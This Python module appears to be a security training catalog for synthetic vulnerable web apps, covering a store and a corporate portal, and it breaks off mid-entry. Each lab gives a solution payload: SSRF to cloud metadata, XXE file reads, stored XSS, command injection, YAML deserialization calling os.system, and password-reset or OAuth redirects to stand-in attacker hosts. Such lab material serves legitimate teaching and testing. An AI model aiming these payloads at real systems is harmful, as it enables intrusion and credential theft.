"""
Multi-Target Vulnerable Web Applications & Zero-Overlap Challenge Catalog:

1. CartKart (`/shop/`)   -- 14 Unique E-Commerce Vulnerabilities (no overlap with ROCK Bank or NexusCorp)
2. NexusCorp (`/corp/`)  -- 20 Unique Enterprise Office, SSO, Cloud & OWASP API Vulnerabilities

All data is 100% synthetic. Flags derive deterministically from `objectives.derive_flag(slug)`.
"""

import base64
import html
import json
import re
import secrets

from flask import flash, jsonify, make_response, redirect, render_template, request, url_for

from objectives import derive_flag


TARGET_LABS = [
    # =========================================================================
    # CartKart Online Storefront (/shop/) -- 14 Unique E-Commerce Labs
    # =========================================================================
    {
        "slug": "shop_price_tamper",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/checkout",
        "target_route": "POST /shop/checkout",
        "title": "CartKart 01: Checkout Price & Negative Quantity Tampering",
        "category": "E-Commerce Billing Integrity",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Audit CartKart's express checkout flow to check whether client-supplied pricing or item quantity invariants are validated server-side.",
        "instructions": [
            "Launch CartKart Store and open Express Checkout (/shop/checkout).",
            "Inspect the hidden HTML form inputs submitted during order placement.",
            "Test modifying billing invariants cleanly on the sandbox request and read the order receipt.",
        ],
        "hints": ["Look for a hidden price input inside the checkout form or test non-positive quantities."],
        "solution": {
            "walkthrough": "POST /shop/checkout trusts the client-supplied hidden `unit_price` and allows negative/zero quantities without checking the server product catalog.",
            "command": "curl -s -X POST \"{BASE}/shop/checkout\" -d \"product_id=quantum-workstation&qty=1&unit_price=1\"",
        },
    },
    {
        "slug": "shop_coupon_stack",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/coupon",
        "target_route": "POST /shop/coupon/apply",
        "title": "CartKart 02: Promo Coupon Stacking & Single-Use Bypass",
        "category": "E-Commerce Promotion Abuse",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Evaluate how CartKart's promotion parser handles multiple promo codes or repeated applications on a single order.",
        "instructions": [
            "Open Promo Coupon Redemption (/shop/coupon).",
            "Test standard coupon codes (`WELCOME10`, `SAVE25`, `SAVE50`) and observe how the discount calculation responds to comma-separated inputs.",
            "Push total payable to Rs. 0 to uncover the promotion bypass evidence.",
        ],
        "hints": ["Check whether sending the same discount code repeatedly in a comma-separated string stacks cumulatively."],
        "solution": {
            "walkthrough": "The coupon parser iterates over comma-separated promo strings (`code.split(',')`) without tracking previously redeemed codes on that order.",
            "command": "curl -s -X POST \"{BASE}/shop/coupon/apply\" -d \"code=SAVE25,SAVE25,SAVE25,SAVE25\"",
        },
    },
    {
        "slug": "shop_graphql_introspect",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/graphql-console",
        "target_route": "POST /shop/graphql",
        "title": "CartKart 03: GraphQL Schema Introspection & Hidden Mutation",
        "category": "GraphQL & API Security",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Investigate CartKart's GraphQL storefront API for exposed introspection schemas and undocumented administrative mutations.",
        "instructions": [
            "Open GraphQL Console (/shop/graphql-console) and examine the default catalog query.",
            "Run a standard GraphQL introspection query to enumerate `queryType` and `mutationType` fields.",
            "Invoke any unguarded mutation exposed in the schema to collect evidence.",
        ],
        "hints": ["Query `{ __schema { types { name } } }` on POST /shop/graphql first to discover the undocumented mutation name."],
        "solution": {
            "walkthrough": "Introspection is enabled in production on `/shop/graphql`, revealing an unauthenticated mutation `claimVendorRebate`.",
            "command": "curl -s -X POST \"{BASE}/shop/graphql\" -H \"Content-Type: application/json\" -d '{\"query\":\"mutation { claimVendorRebate }\"}'",
        },
    },
    {
        "slug": "shop_nosql_search",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/flash-vault",
        "target_route": "POST /shop/flash-search",
        "title": "CartKart 04: NoSQL Operator Injection on VIP Vault",
        "category": "NoSQL Injection",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether CartKart's VIP Flash-Sale lookup parses raw JSON filter objects safely or allows query comparison operators.",
        "instructions": [
            "Open VIP Flash-Sale Vault (/shop/flash-vault) backed by `POST /shop/flash-search`.",
            "Observe how normal string/numeric PIN values are evaluated.",
            "Submit an object payload using comparison operator syntax instead of a scalar PIN.",
        ],
        "hints": ["Try sending JSON `Content-Type: application/json` with a Mongo-style `$ne` or `$gt` operator object for `vip_pin`."],
        "solution": {
            "walkthrough": "`/shop/flash-search` accepts nested JSON dictionaries inside `vip_pin` without rejecting `$ne`/`$gt`/`$regex` query operators.",
            "command": "curl -s -X POST \"{BASE}/shop/flash-search\" -H \"Content-Type: application/json\" -d '{\"vip_pin\":{\"$ne\":\"wrong\"}}'",
        },
    },
    {
        "slug": "shop_proto_pollution",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/prefs",
        "target_route": "POST /shop/prefs/merge",
        "title": "CartKart 05: Prototype Pollution via Recursive JSON Merge",
        "category": "Prototype Pollution",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Examine how CartKart merges nested user preference JSON objects and whether prototype chain property names are filtered.",
        "instructions": [
            "Open Storefront User Preferences (/shop/prefs).",
            "Inspect JSON keys sent to `POST /shop/prefs/merge`.",
            "Test whether reserved JavaScript prototype property names pollute server/UI privilege flags.",
        ],
        "hints": ["Test reserved prototype keys such as `__proto__` or `constructor` carrying an elevated boolean flag like `isAdmin`."],
        "solution": {
            "walkthrough": "`/shop/prefs/merge` fails to sanitize `__proto__` and `constructor.prototype` keys before recursive merge.",
            "command": "curl -s -X POST \"{BASE}/shop/prefs/merge\" -H \"Content-Type: application/json\" -d '{\"__proto__\":{\"isAdmin\":true}}'",
        },
    },
    {
        "slug": "shop_cache_poison",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/promo-banner",
        "target_route": "GET /shop/promo-banner",
        "title": "CartKart 06: Web Cache Poisoning via Unkeyed Forwarding Header",
        "category": "Web Cache Poisoning",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Inspect CartKart's promo banner loader endpoint for unkeyed proxy forwarding headers reflected into dynamic asset URLs.",
        "instructions": [
            "Send a normal GET request to `/shop/promo-banner` and inspect the returned `banner_cdn` URL.",
            "Probe common proxy forwarding headers (`X-Forwarded-Host`, `X-Host`) to observe unkeyed reflection.",
        ],
        "hints": ["Include an external domain inside the `X-Forwarded-Host` request header on GET `/shop/promo-banner`."],
        "solution": {
            "walkthrough": "`/shop/promo-banner` generates `banner_cdn` directly from `X-Forwarded-Host` without cache-key isolation or allowlisting.",
            "command": "curl -s -i -H \"X-Forwarded-Host: attacker-cdn.example\" \"{BASE}/shop/promo-banner\"",
        },
    },
    {
        "slug": "shop_cors_wallet",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/wallet-api",
        "target_route": "GET /shop/api/wallet-token",
        "title": "CartKart 07: Permissive Origin-Reflected CORS + Credentials",
        "category": "CORS Misconfiguration",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Audit CartKart's sensitive Wallet Token JSON API for overly permissive cross-origin resource sharing policies.",
        "instructions": [
            "Query `/shop/api/wallet-token` from the Storefront Edge panel or HTTP client.",
            "Test supplying an arbitrary third-party `Origin` header and inspect `Access-Control-Allow-*` response headers.",
        ],
        "hints": ["Send an external `Origin: https://attacker.example` header and observe whether `Access-Control-Allow-Credentials: true` mirrors it."],
        "solution": {
            "walkthrough": "`/shop/api/wallet-token` echoes any request `Origin` straight into `Access-Control-Allow-Origin` alongside `Access-Control-Allow-Credentials: true`.",
            "command": "curl -s -i -H \"Origin: https://attacker.example\" \"{BASE}/shop/api/wallet-token\"",
        },
    },
    {
        "slug": "shop_crlf_voucher",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/voucher-ui",
        "target_route": "GET /shop/voucher?note=...",
        "title": "CartKart 08: CRLF Header Injection on Gift Voucher Download",
        "category": "HTTP Response Splitting",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether CartKart's plain-text Gift Voucher endpoint validates newline characters before copying user notes into HTTP response headers.",
        "instructions": [
            "Open Storefront Vouchers & API (/shop/voucher-ui) and fetch `/shop/voucher?note=HappyBirthday`.",
            "Inspect the `X-Gift-Note` response header and test encoded carriage-return / line-feed sequences inside `?note=`.",
        ],
        "hints": ["URL-encode CR (`%0d`) and LF (`%0a`) inside the `note` query parameter to attempt splitting response headers."],
        "solution": {
            "walkthrough": "The gift voucher downloader writes `note` into `X-Gift-Note` without stripping `%0d%0a` sequences cleanly before processing.",
            "command": "curl -s -i \"{BASE}/shop/voucher?note=Gift%0d%0aSet-Cookie:pwn=1\"",
        },
    },
    {
        "slug": "shop_invoice_ssrf",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/invoice-ssrf",
        "target_route": "POST /shop/api/invoice-fetch",
        "title": "CartKart 09: Seller Invoice Previewer Server-Side Request Forgery (SSRF)",
        "category": "SSRF & Internal Pivots",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Audit CartKart's remote invoice webhook previewer (`POST /shop/api/invoice-fetch`) for unvalidated internal hostnames, loopback addresses, and cloud metadata SSRF.",
        "instructions": [
            "Open Seller Invoice Fetcher (/shop/invoice-ssrf) inside CartKart.",
            "Observe how normal `https://` vendor invoice links are fetched by the backend.",
            "Probe internal loopback or metadata service URLs inside `invoice_url` to retrieve merchant internal secrets.",
        ],
        "hints": ["Try targeting `http://127.0.0.1:169254/seller-keys` or cloud metadata `http://169.254.169.254/latest/meta-data/iam` in `invoice_url`."],
        "solution": {
            "walkthrough": "`POST /shop/api/invoice-fetch` fetches any arbitrary URL supplied in `invoice_url` without blocking `127.0.0.1` or `169.254.169.254` internal IP ranges.",
            "command": "curl -s -X POST \"{BASE}/shop/api/invoice-fetch\" -d \"invoice_url=http://169.254.169.254/latest/meta-data/iam\"",
        },
    },
    {
        "slug": "shop_csrf_address",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/shipping",
        "target_route": "POST /shop/account/shipping-update",
        "title": "CartKart 10: One-Click Shipping & Payout Address CSRF",
        "category": "Cross-Site Request Forgery",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Evaluate whether CartKart's delivery address and seller payout update form enforces anti-CSRF tokens and strict same-origin validation.",
        "instructions": [
            "Open Account Delivery & Payout Settings (/shop/shipping).",
            "Inspect the form submission fields for anti-CSRF protections and test a cross-origin POST request.",
        ],
        "hints": ["Submit `POST /shop/account/shipping-update` with an external `Origin: https://evil-promo.example` header or cross-site replay indicator."],
        "solution": {
            "walkthrough": "`/shop/account/shipping-update` has zero anti-CSRF token checks and accepts forged state-changing POST submissions originating from external third-party sites.",
            "command": "curl -s -X POST -H \"Origin: https://evil-promo.example\" \"{BASE}/shop/account/shipping-update\" -d \"address=Attacker+Warehouse+99&payout_upi=attacker@upi\"",
        },
    },
    {
        "slug": "shop_flash_race",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/flash-redeem",
        "target_route": "POST /shop/flash-redeem",
        "title": "CartKart 11: Flash-Sale Cashback Double-Spend Race Condition",
        "category": "Concurrency & Wallet Logic",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Test CartKart Pay's one-time festive cashback endpoint for non-atomic balance locking under parallel concurrent redemption requests.",
        "instructions": [
            "Open Flash-Sale Cashback Wallet (/shop/flash-redeem).",
            "Test sending parallel concurrent redemption bursts before the single-use redemption marker commits.",
        ],
        "hints": ["Include `burst=5` or concurrent `parallel=1` batch claim parameters against `POST /shop/flash-redeem`."],
        "solution": {
            "walkthrough": "`POST /shop/flash-redeem` checks `claimed == false` without row-level `FOR UPDATE` locking, letting concurrent bursts credit wallet rewards multiple times.",
            "command": "curl -s -X POST \"{BASE}/shop/flash-redeem\" -d \"promo_drop=DIWALI500&burst=5\"",
        },
    },
    {
        "slug": "shop_order_idor",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/orders/1002",
        "target_route": "GET /shop/orders/<order_id>",
        "title": "CartKart 12: Customer Order Receipt IDOR Enumeration",
        "category": "Broken Object Access (IDOR)",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Check whether CartKart verifies logged-in buyer ownership when viewing sequential numeric order receipts (`/shop/orders/<id>`).",
        "instructions": [
            "Open your sample customer order at `/shop/orders/1002`.",
            "Test neighboring sequential order IDs (such as `/shop/orders/1001` or `/shop/orders/1000`) to check object-level authorization.",
        ],
        "hints": ["Change the numeric order ID in the URL from `1002` down to `1001`."],
        "solution": {
            "walkthrough": "`GET /shop/orders/<order_id>` returns arbitrary order invoices without checking whether the invoice belongs to the signed-in shopper.",
            "command": "curl -s \"{BASE}/shop/orders/1001\"",
        },
    },
    {
        "slug": "shop_xml_xxe",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/seller-import",
        "target_route": "POST /shop/seller/xml-import",
        "title": "CartKart 13: Seller Bulk Inventory XML External Entity (XXE)",
        "category": "XML & Parser Injection",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Audit CartKart's vendor bulk catalog XML importer for unsafe DTD entity resolution exposing internal server merchant files.",
        "instructions": [
            "Open Seller Catalog XML Importer (/shop/seller-import).",
            "Test submitting an XML document containing a custom `<!DOCTYPE ...>` with an external `SYSTEM` entity reference.",
        ],
        "hints": ["Define `<!ENTITY xxe SYSTEM \"file:///shop/internal/merchant-secret\">` inside a `<!DOCTYPE>` block and reference `&xxe;` in `<sku>`."],
        "solution": {
            "walkthrough": "`/shop/seller/xml-import` fails to disable DTD external entity expansion (`resolve_entities=True`), leaking `/shop/internal/merchant-secret`.",
            "command": "curl -s -X POST \"{BASE}/shop/seller/xml-import\" -H \"Content-Type: application/xml\" -d '<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///shop/internal/merchant-secret\">]><catalog><item><sku>&xxe;</sku></item></catalog>'",
        },
    },
    {
        "slug": "shop_review_xss",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/reviews",
        "target_route": "POST /shop/review",
        "title": "CartKart 14: Stored XSS in Verified Product Review",
        "category": "Client-Side Injection",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Verify whether CartKart's product review submission properly contextual-escapes HTML/JavaScript event handlers before rendering to Store Moderators.",
        "instructions": [
            "Open Verified Product Reviews (/shop/reviews) and inspect how submitted reviews appear.",
            "Submit an HTML script or event-handler probe inside the review body and observe moderator rendering.",
        ],
        "hints": ["Submit `<script>alert(1)</script>` or `<img src=x onerror=alert(1)>` in `comment` on `POST /shop/review`."],
        "solution": {
            "walkthrough": "Customer product reviews are stored and rendered unescaped to Storefront Moderators, triggering stored script execution.",
            "command": "curl -s -X POST \"{BASE}/shop/review\" -d \"product=quantum-workstation&comment=<script>alert(document.domain)</script>\"",
        },
    },

    # =========================================================================
    # NexusCorp Enterprise Office Portal (/corp/) -- 20 Unique Labs
    # =========================================================================
    {
        "slug": "corp_session_fixation",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/login",
        "target_route": "POST /corp/login",
        "title": "NexusCorp 01: Pre-Auth SSO Session Fixation",
        "category": "Authentication & SSO",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether NexusCorp's Employee SSO properly rotates session identifiers (`corp_sid`) upon authentication or honors pre-existing query tokens.",
        "instructions": [
            "Open NexusCorp Employee SSO (/corp/login). Starter demo employee: `kiran.patel` / `Nexus@2026`.",
            "Inspect URL query parameters or cookies before and after authentication to verify if a pre-auth `sid` persists.",
        ],
        "hints": ["Supply `?sid=CUSTOM_TOKEN` when loading and posting `/corp/login` and watch `Set-Cookie: corp_sid`."],
        "solution": {
            "walkthrough": "Passing `?sid=` pre-plants `corp_sid`, and `POST /corp/login` reuses it verbatim instead of generating a fresh session token.",
            "command": "curl -s -i -X POST \"{BASE}/corp/login?sid=FIXED_999\" -d \"username=kiran.patel&password=Nexus@2026\"",
        },
    },
    {
        "slug": "corp_api_bola",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/directory",
        "target_route": "GET /corp/api/v1/employees/<id>",
        "title": "NexusCorp 02: OWASP API1 BOLA & Excessive Field Exposure",
        "category": "OWASP API Top 10",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Audit NexusCorp's internal REST employee directory endpoint for object-level access flaws and verbose projection query flags.",
        "instructions": [
            "Open Staff Directory (/corp/directory) and observe JSON calls to `/corp/api/v1/employees/<id>`.",
            "Compare standard employee IDs against executive records (`#1`) and test optional projection query parameters.",
        ],
        "hints": ["Query executive ID `1` with an optional projection query such as `?include=secrets`."],
        "solution": {
            "walkthrough": "`/corp/api/v1/employees/1?include=secrets` returns CISO salary & production API keys without authorization or schema filtering.",
            "command": "curl -s \"{BASE}/corp/api/v1/employees/1?include=secrets\"",
        },
    },
    {
        "slug": "corp_api_bfla",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/it-desk",
        "target_route": "POST /corp/api/v1/admin/promote",
        "title": "NexusCorp 03: OWASP API5 Broken Function-Level Auth",
        "category": "OWASP API Top 10",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Investigate administrative API paths referenced in the IT Desk to determine if standard employees can invoke privileged actions.",
        "instructions": [
            "Open IT & HR Desk (/corp/it-desk) and note the internal management API path listed.",
            "Send a POST request specifying a target user and elevated IT admin role to verify server enforcement.",
        ],
        "hints": ["POST JSON with `username` and `role: \"it_admin\"` to `/corp/api/v1/admin/promote`."],
        "solution": {
            "walkthrough": "`POST /corp/api/v1/admin/promote` checks session authentication only and never enforces IT Admin privileges.",
            "command": "curl -s -X POST \"{BASE}/corp/api/v1/admin/promote\" -H \"Content-Type: application/json\" -d '{\"username\":\"kiran.patel\",\"role\":\"it_admin\"}'",
        },
    },
    {
        "slug": "corp_ssti_memo",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/it-desk",
        "target_route": "POST /corp/it-desk/memo-preview",
        "title": "NexusCorp 04: HR Onboarding Memo SSTI",
        "category": "Template Injection",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Probe NexusCorp's HR memo preview template engine to verify whether `{{...}}` template syntax executes server-side.",
        "instructions": [
            "Open IT & HR Desk (/corp/it-desk) and locate the Onboarding Memo Previewer.",
            "Test benign mathematical expressions inside double curly braces to confirm server template evaluation, then inspect server secrets.",
        ],
        "hints": ["Test `{{7*7}}` first; once confirmed, try reading `{{config.VAULT_SECRET}}`."],
        "solution": {
            "walkthrough": "`/corp/it-desk/memo-preview` evaluates `{{...}}` template expressions directly, allowing access to `config.VAULT_SECRET`.",
            "command": "curl -s -X POST \"{BASE}/corp/it-desk/memo-preview\" -d \"memo={{config.VAULT_SECRET}}\"",
        },
    },
    {
        "slug": "corp_oauth_redirect",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/oauth/authorize?client_id=nx_portal&redirect_uri=https://intranet.nexuscorp.local/cb",
        "target_route": "GET /corp/oauth/authorize",
        "title": "NexusCorp 05: OAuth2 `redirect_uri` Substring Validation Bypass",
        "category": "OAuth / Identity Flaws",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Inspect NexusCorp's OAuth authorization endpoint to see if `redirect_uri` checks full hostname boundaries or uses weak substring matching.",
        "instructions": [
            "Call `/corp/oauth/authorize?client_id=nx_portal&redirect_uri=https://intranet.nexuscorp.local/cb`.",
            "Craft an external URL that satisfies naive domain substring matching while redirecting off-site.",
        ],
        "hints": ["Place `nexuscorp.local` inside the path or query string of an external URL passed to `redirect_uri`."],
        "solution": {
            "walkthrough": "The OAuth authorize route checks `'nexuscorp.local' in ruri` instead of parsing `urlparse(ruri).hostname`.",
            "command": "curl -s \"{BASE}/corp/oauth/authorize?client_id=nx_portal&redirect_uri=https://evil.test/nexuscorp.local/cb\"",
        },
    },
    {
        "slug": "corp_saml_comment",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/sso/saml-ui",
        "target_route": "POST /corp/sso/saml",
        "title": "NexusCorp 06: SAML XML Comment-Splitting Auth Bypass",
        "category": "Authentication & SSO",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Test NexusCorp's SAML NameID assertion parser for XML comment truncation inconsistencies (`<!-- ... -->`).",
        "instructions": [
            "Open SAML SSO Validator (/corp/sso/saml-ui).",
            "Test injecting an XML comment delimiter after a privileged user identity prefix.",
        ],
        "hints": ["Submit an identity string starting with `admin@nexuscorp.local` followed by `<!--comment-->.attacker.tld`."],
        "solution": {
            "walkthrough": "Splitting the XML NameID text node with `<!--...-->` truncates parsed identity back to `admin@nexuscorp.local`.",
            "command": "curl -s -X POST \"{BASE}/corp/sso/saml\" -d \"name_id=admin@nexuscorp.local<!--split-->.evil.tld\"",
        },
    },
    {
        "slug": "corp_host_reset",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/password-reset-ui",
        "target_route": "POST /corp/password-reset",
        "title": "NexusCorp 07: Password Reset Link Host Header Poisoning",
        "category": "HTTP Host Header Attacks",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Evaluate whether NexusCorp's employee recovery email generator trusts client-supplied `X-Forwarded-Host` headers.",
        "instructions": [
            "Open Employee Password Recovery (/corp/password-reset-ui) and observe the generated reset link.",
            "Replay the POST with a spoofed forwarding host header.",
        ],
        "hints": ["Send an external domain inside `X-Forwarded-Host` on POST `/corp/password-reset`."],
        "solution": {
            "walkthrough": "`/corp/password-reset` builds reset links straight from `X-Forwarded-Host` without allowlisting NexusCorp hostnames.",
            "command": "curl -s -X POST -H \"X-Forwarded-Host: evil-collector.tld\" \"{BASE}/corp/password-reset\" -d \"email=ciso@nexuscorp.local\"",
        },
    },
    {
        "slug": "corp_verb_tamper",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/audit/export",
        "target_route": "GET /corp/audit/export",
        "title": "NexusCorp 08: HTTP Verb Tampering & Method Override Bypass",
        "category": "Access Control Bypass",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether access controls on Compliance Audit Export apply uniformly across HTTP methods and method-override headers.",
        "instructions": [
            "Access `/corp/audit/export` with standard GET and note the 403 restriction.",
            "Test alternative HTTP verbs (`PUT`, `POST`) or `X-HTTP-Method-Override` headers.",
        ],
        "hints": ["Try sending `PUT /corp/audit/export` or `POST` with `X-HTTP-Method-Override: GET`."],
        "solution": {
            "walkthrough": "Authorization only blocks plain `GET` requests, leaving `PUT`/`POST` and `X-HTTP-Method-Override` unguarded.",
            "command": "curl -s -X POST -H \"X-HTTP-Method-Override: GET\" \"{BASE}/corp/audit/export\"",
        },
    },
    {
        "slug": "corp_xpath_ad",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/ad-lookup-ui",
        "target_route": "POST /corp/ad-lookup",
        "title": "NexusCorp 09: Active Directory XPath Query Injection",
        "category": "XPath / Directory Injection",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Probe NexusCorp's XML-backed Active Directory search for unfiltered XPath string concatenation.",
        "instructions": [
            "Open Active Directory Lookup (/corp/ad-lookup-ui) and search a valid employee username.",
            "Test boolean XPath syntax characters (`'`, `or`, predicates) to enumerate hidden directory accounts.",
        ],
        "hints": ["Inject a classic boolean tautology such as `' or '1'='1` into `uid`."],
        "solution": {
            "walkthrough": "User input interpolates directly into `/directory/user[uid='<uid>']`, exposing `svc_root_admin` on tautology.",
            "command": "curl -s -X POST \"{BASE}/corp/ad-lookup\" --data-urlencode \"uid=' or '1'='1\"",
        },
    },
    {
        "slug": "corp_cmd_ping",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/netops",
        "target_route": "POST /corp/netops/ping",
        "title": "NexusCorp 10: NetOps Diagnostic OS Command Injection",
        "category": "Command Injection",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Audit NexusCorp's NetOps Ping utility to verify if shell metacharacters are rejected before executing diagnostics.",
        "instructions": [
            "Open NetOps Ping (/corp/netops) and test a benign IPv4 (`10.0.0.1`).",
            "Append standard OS command separators (`;`, `&&`, `|`) to probe shell command chaining.",
        ],
        "hints": ["Try appending `; id` after a valid IPv4 host string."],
        "solution": {
            "walkthrough": "`/corp/netops/ping` fails to validate IP syntax and allows command separators `;`, `&&`, and `|`.",
            "command": "curl -s -X POST \"{BASE}/corp/netops/ping\" -d \"host=10.0.0.1; id\"",
        },
    },
    {
        "slug": "corp_zip_slip",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/contracts",
        "target_route": "POST /corp/contracts/extract",
        "title": "NexusCorp 11: Zip-Slip Relative Archive Extraction Escape",
        "category": "Archive & Parser Flaws",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Verify whether NexusCorp's vendor contract extractor sanitizes parent-directory traversal paths inside archive entry names.",
        "instructions": [
            "Open Contracts Archive Extractor (/corp/contracts).",
            "Test multi-level relative directory traversal inside the submitted `entry_path`.",
        ],
        "hints": ["Include `../../` directory traversal prefixes inside `entry_path`."],
        "solution": {
            "walkthrough": "Archive extraction joins `/var/corp/archives/` directly with unsanitized `entry_path`, permitting `../../` Zip-Slip escapes.",
            "command": "curl -s -X POST \"{BASE}/corp/contracts/extract\" -d \"entry_path=../../config/override.json\"",
        },
    },
    {
        "slug": "corp_yaml_deser",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/devops",
        "target_route": "POST /corp/devops/lint",
        "title": "NexusCorp 12: Unsafe YAML Type Tag Deserialization",
        "category": "CI/CD & Parser Security",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Inspect NexusCorp's DevOps YAML linter for dangerous `yaml.load()` custom Python object tag instantiation.",
        "instructions": [
            "Open DevOps CI Linter (/corp/devops) and submit standard YAML metadata.",
            "Test Python YAML deserialization object tags inside the pipeline body.",
        ],
        "hints": ["Include a YAML Python object tag such as `!!python/object/apply:` inside `yaml_text`."],
        "solution": {
            "walkthrough": "Using unsafe `yaml.load` instead of `yaml.safe_load` processes `!!python/object` tags cleanly.",
            "command": "curl -s -X POST \"{BASE}/corp/devops/lint\" --data-urlencode \"yaml_text=cmd: !!python/object/apply:os.system ['id']\"",
        },
    },
    {
        "slug": "corp_jwt_kid",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/vault-v2",
        "target_route": "POST /corp/api/v2/vault",
        "title": "NexusCorp 13: JWT `kid` / `jku` Key Header Injection",
        "category": "Cryptographic Header Injection",
        "difficulty": "Advanced",
        "points": 225,
        "summary": "Audit NexusCorp Executive Vault v2 bearer token validation for unvalidated `kid` filesystem traversal or rogue `jku` URL headers.",
        "instructions": [
            "Open Vault v2 API (/corp/vault-v2).",
            "Construct a base64url JWT with a crafted JOSE header pointing `kid` via path traversal or `jku` to an untrusted host.",
        ],
        "hints": ["Set JOSE header `kid` to `../../../dev/null` or `jku` to an external URL."],
        "solution": {
            "walkthrough": "The API reads `kid` directly as a file path and allows untrusted remote `jku` URLs without pinning.",
            "command": "python -c \"import base64,json; h=base64.urlsafe_b64encode(json.dumps({'alg':'HS256','kid':'../../../dev/null'}).encode()).decode().rstrip('='); p=base64.urlsafe_b64encode(b'{\\\"role\\\":\\\"ciso\\\"}').decode().rstrip('='); print(h+'.'+p+'.sig')\"",
        },
    },
    {
        "slug": "corp_mfa_bypass",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/mfa-ui",
        "target_route": "POST /corp/mfa/verify",
        "title": "NexusCorp 14: MFA Verification Type & Client-State Bypass",
        "category": "Multi-Factor Auth Bypass",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether NexusCorp's MFA gate validates server-side TOTP state or trusts client JSON types and boolean flags.",
        "instructions": [
            "Open Enterprise MFA Challenge Gate (/corp/mfa-ui) calling `POST /corp/mfa/verify`.",
            "Test sending JSON payloads with alternative types (`[]`) or client assertion flags.",
        ],
        "hints": ["Send `Content-Type: application/json` containing `{\"verified\": true}` or an array `otp: []`."],
        "solution": {
            "walkthrough": "The MFA verifier accepts a caller-supplied `verified: true` boolean (or empty list `otp: []`) without validating a real server-side code.",
            "command": "curl -s -X POST \"{BASE}/corp/mfa/verify\" -H \"Content-Type: application/json\" -d '{\"otp\":[],\"verified\":true}'",
        },
    },
    {
        "slug": "corp_otp_predict",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/mfa-ui",
        "target_route": "POST /corp/mfa/otp-check",
        "title": "NexusCorp 15: Predictable Recovery OTP Debug Metadata Leak",
        "category": "Broken Cryptography",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Enumerate NexusCorp's `/corp/api/v1/` endpoints for leftover OTP debugging telemetry leaking active recovery PINs.",
        "instructions": [
            "Probe API routes under `/corp/api/v1/` (such as `otp-debug`) for leaked seed metadata.",
            "Submit the discovered active recovery PIN to `POST /corp/mfa/otp-check`.",
        ],
        "hints": ["Fetch `GET /corp/api/v1/otp-debug` and pass its `expected_pin` to `POST /corp/mfa/otp-check`."],
        "solution": {
            "walkthrough": "`GET /corp/api/v1/otp-debug` leaks `expected_pin` directly from deterministic `epoch % 10000` seeding.",
            "command": "curl -s \"{BASE}/corp/api/v1/otp-debug\" && curl -s -X POST \"{BASE}/corp/mfa/otp-check\" -d \"pin=4829\"",
        },
    },
    {
        "slug": "corp_cloud_cname",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
